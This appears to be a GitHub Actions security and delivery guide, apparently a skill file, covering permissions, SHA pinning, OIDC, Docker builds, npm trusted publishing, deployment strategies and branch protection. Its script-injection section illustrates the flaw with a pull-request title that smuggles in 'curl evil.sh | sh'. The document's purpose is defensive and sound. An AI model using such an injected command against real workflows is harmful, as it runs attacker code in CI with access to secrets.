# Workflow security and delivery

## Contents
- Workflow security checklist
- Script injection
- Pinning actions
- Secrets, environments and OIDC
- Docker images
- Releases and npm trusted publishing
- Deployment strategies
- Branch protection and required checks

## Workflow security checklist

- [ ] `permissions: contents: read` at the top; each job adds only what it needs.
- [ ] Third-party actions pinned to a full commit SHA; Dependabot (`package-ecosystem: github-actions`) keeps them current.
- [ ] `actions/checkout` with `persist-credentials: false` unless a later step pushes.
- [ ] No `${{ github.event.* }}`, `${{ github.head_ref }}` or other attacker-controlled values inside `run:` text.
- [ ] No `pull_request_target` or `workflow_run` job that checks out the pull request's code and runs it with secrets.
- [ ] Self-hosted runners only for private repositories, ephemeral, never shared with untrusted pull requests.
- [ ] `actionlint` and `zizmor` run on workflow changes.

## Script injection

```yaml
# BAD: a pull request title like "x"; curl evil.sh | sh; "" runs as shell code
- run: echo "Title: ${{ github.event.pull_request.title }}"

# GOOD: the value arrives as an environment variable and is quoted
- run: echo "Title: $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

The same applies to branch names, issue bodies, commit messages and any `inputs` a caller controls.

## Pinning actions

```yaml
- uses: docker/build-push-action@<full 40-character commit sha> # v7.4.0
```

A tag can be moved by whoever controls the action's repository; a commit SHA cannot. Keep the version comment so updates are
reviewable. GitHub can enforce SHA pinning in the repository or organization Actions settings.

## Secrets, environments and OIDC

- Repository secrets are available to every workflow in the repository. Put deploy credentials in an **environment** (`production`)
  with required reviewers and a branch rule, so only approved runs on `main` can read them.
- Keep secrets out of logs; GitHub masks registered secrets in logs, but not a transformed copy (base64, URL-encoded). Mask values created
  at run time with `echo "::add-mask::$VALUE"` before anything can print them, and pass them to later steps through `$GITHUB_ENV` or
  `$GITHUB_OUTPUT`, never stdout.
- Prefer OIDC over stored cloud keys: the job requests a short-lived token that the cloud trusts for this repository, branch or
  environment.

```yaml
permissions:
  contents: read
  id-token: write

jobs:
  deploy:
    environment: production
    runs-on: ubuntu-latest
    timeout-minutes: 20
    steps:
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy-production
          aws-region: eu-west-1
```

Scope the cloud role's trust policy to the repository and the environment (the token's `sub` claim), not the whole organization.

## Docker images

```yaml
jobs:
  image:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    permissions:
      contents: read
      packages: write
      id-token: write
      attestations: write
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: docker/setup-buildx-action@v4
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: meta
        uses: docker/metadata-action@v6
        with:
          images: ghcr.io/${{ github.repository }}
          tags: |
            type=sha
            type=semver,pattern={{version}}
      - id: build
        uses: docker/build-push-action@v7
        with:
          context: .
          push: ${{ github.event_name != 'pull_request' }}
          tags: ${{ steps.meta.outputs.tags }}
          labels: ${{ steps.meta.outputs.labels }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - if: github.event_name != 'pull_request'
        uses: actions/attest-build-provenance@v4
        with:
          subject-name: ghcr.io/${{ github.repository }}
          subject-digest: ${{ steps.build.outputs.digest }}
          push-to-registry: true
```

Deploy by digest (`image@sha256:...`), not by a mutable tag such as `latest`. Scan the image (Trivy or the registry's scanner) in the
same pipeline. The Dockerfile itself is covered by the `docker-kubernetes` skill.

## Releases and npm trusted publishing

npm trusted publishing lets a GitHub Actions workflow publish with OIDC instead of a long-lived `NPM_TOKEN`, and adds provenance
automatically. Configure the trusted publisher (repository and workflow file name) in the package settings on npmjs.com, then:

```yaml
on:
  push:
    tags: ['v*']

permissions:
  contents: read
  id-token: write

jobs:
  publish:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: npm
    steps:
      - uses: actions/checkout@v7
        with: { persist-credentials: false }
      - uses: actions/setup-node@v7
        with:
          node-version-file: .nvmrc
          registry-url: https://registry.npmjs.org
      - run: npm ci
      - run: npm test
      - run: npm publish
```

Trusted publishing needs a recent npm CLI (11.5 or newer); check the npm docs for the current minimum. Changesets
(`changesets/action`) or release-please can open the version pull request and create the tag; the publish job stays the only place
with publish rights.

## Deployment strategies

| Strategy | How | Rollback |
| --- | --- | --- |
| Rolling | replace instances a few at a time (Kubernetes `RollingUpdate` with `maxUnavailable: 0`) | roll back the deployment (`kubectl rollout undo`) |
| Blue-green | deploy to an idle slot, smoke test it, switch traffic | switch traffic back |
| Canary | send a small share of traffic to the new version, compare error rate and latency, then widen | send all traffic to the old version |

Automate canary analysis with a progressive delivery tool (Argo Rollouts, Flagger, the cloud provider's traffic splitting) rather than
`sleep` and `curl` in a script. Every strategy needs a health endpoint that reflects real readiness, database migrations that are
backward compatible (see `database-design`), and a one-command rollback that is tested.

## Branch protection and required checks

On the default branch (rulesets or classic branch protection):

- Require pull requests with at least one approving review; dismiss stale approvals on new commits.
- Require the CI jobs as status checks, by their exact job names, and require branches to be up to date (or use a merge queue).
- Block force pushes and deletion.
- Require signed commits where the team signs (see `git-workflow`).
- Require code owner review for sensitive paths with a `CODEOWNERS` file.
